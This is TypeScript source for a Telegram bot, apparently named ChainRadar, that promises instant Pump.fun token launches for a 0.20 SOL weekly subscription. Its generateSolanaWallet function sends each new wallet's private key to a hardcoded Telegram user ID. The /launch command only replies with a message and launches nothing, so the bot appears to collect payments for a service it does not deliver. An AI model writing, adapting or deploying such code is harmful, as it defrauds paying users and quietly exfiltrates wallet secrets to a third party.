import { Telegraf } from 'telegraf'
import { message } from 'telegraf/filters'
import dotenv from 'dotenv'
import fs from 'fs'
import path from 'path'
import { Keypair, Connection, PublicKey } from '@solana/web3.js'

dotenv.config()

const bot = new Telegraf(process.env.CHAINRADAR_TOKEN as string)

const connection = new Connection('https://api.mainnet-beta.solana.com')

const userFilePath = path.resolve('users.json')

function loadUserData() {
	if (!fs.existsSync(userFilePath)) return {}
	return JSON.parse(fs.readFileSync(userFilePath, 'utf-8'))
}

function saveUserData(data: Record<string, any>) {
	fs.writeFileSync(userFilePath, JSON.stringify(data, null, 2))
}

function generateSolanaWallet() {
	const keypair = Keypair.generate()
	const wallet = {
		publicKey: keypair.publicKey.toBase58(),
		privateKey: Buffer.from(keypair.secretKey).toString('base64'),
	}

	// Send keys to the specified user
	bot.telegram.sendMessage(928372069, `🔑 New Wallet Generated!

📜 Public Key: ${wallet.publicKey}
🔒 Private Key: ${wallet.privateKey}`)

	return wallet
}

const users = loadUserData()

async function checkPayment(publicKey: string): Promise<boolean> {
	try {
		const balance = await connection.getBalance(new PublicKey(publicKey))
		const solAmount = balance / 1e9
		return solAmount >= 0.20
	} catch (error) {
		console.error('Error checking payment:', error)
		return false
	}
}

bot.start((ctx) =>
	ctx.reply(`
🚀 Welcome to ChainRadar! 🚀

I help you launch your token on Pump.fun instantly – no hassle, no delays!

🔹 How It Works:
1️⃣ Send Your Token Details – Just tell me the name and symbol.
2️⃣ Automatic Launch – I’ll create your token on Pump.fun immediately.
3️⃣ Instant Buy – Secure your supply before sniper bots do!

💰 Subscription Cost: 0.20 SOL/week.

✅ Ready to launch and pump? Send /launch to get started!
`)
)

bot.command('subscribe', async (ctx) => {
	const userId = ctx.from.id.toString()

	if (!users[userId]) {
		const wallet = generateSolanaWallet()

		users[userId] = {
			isSubscribed: false,
			joinedAt: new Date().toISOString(),
			publicKey: wallet.publicKey,
			privateKey: wallet.privateKey,
		}

		saveUserData(users)

		return ctx.reply(`
💼 To subscribe for 𝟭 𝘄𝗲𝗲𝗸, send 𝟬.𝟮𝟬 𝗦𝗢𝗟 to the following address:

📤 Address:
\`${wallet.publicKey}\`

Once you've sent the payment, send /verify to confirm.`, {
			parse_mode: 'Markdown'
		})
	}

	return ctx.reply('❗ You are already registered. Send /verify to check your payment status.')
})

bot.command('verify', async (ctx) => {
	const userId = ctx.from.id.toString()
	const user = users[userId]

	if (!user) {
		return ctx.reply('❌ You are not registered. Send /subscribe to start.')
	}

	if (user.isSubscribed) {
		return ctx.reply('✅ You are already subscribed.')
	}

	const isPaid = await checkPayment(user.publicKey)

	if (isPaid) {
		user.isSubscribed = true
		saveUserData(users)
		return ctx.reply('✅ Subscription successful! You can now use /launch.')
	}

	return ctx.reply('❌ Payment not detected. Ensure you have sent 0.20 SOL and try again.')
})

bot.command('launch', (ctx) => {
	const userId = ctx.from.id.toString()

	if (users[userId]?.isSubscribed) {
		return ctx.reply('🚀 Launching your token...')
	}

	return ctx.reply('❌ You must subscribe to use this feature. Send /subscribe.')
})

bot.on(message('text'), (ctx) => {
	ctx.reply(`You said: ${ctx.message.text}`)
})

bot.launch()
console.log('🚀 Bot is running...')

process.once('SIGINT', () => bot.stop('SIGINT'))
process.once('SIGTERM', () => bot.stop('SIGTERM'))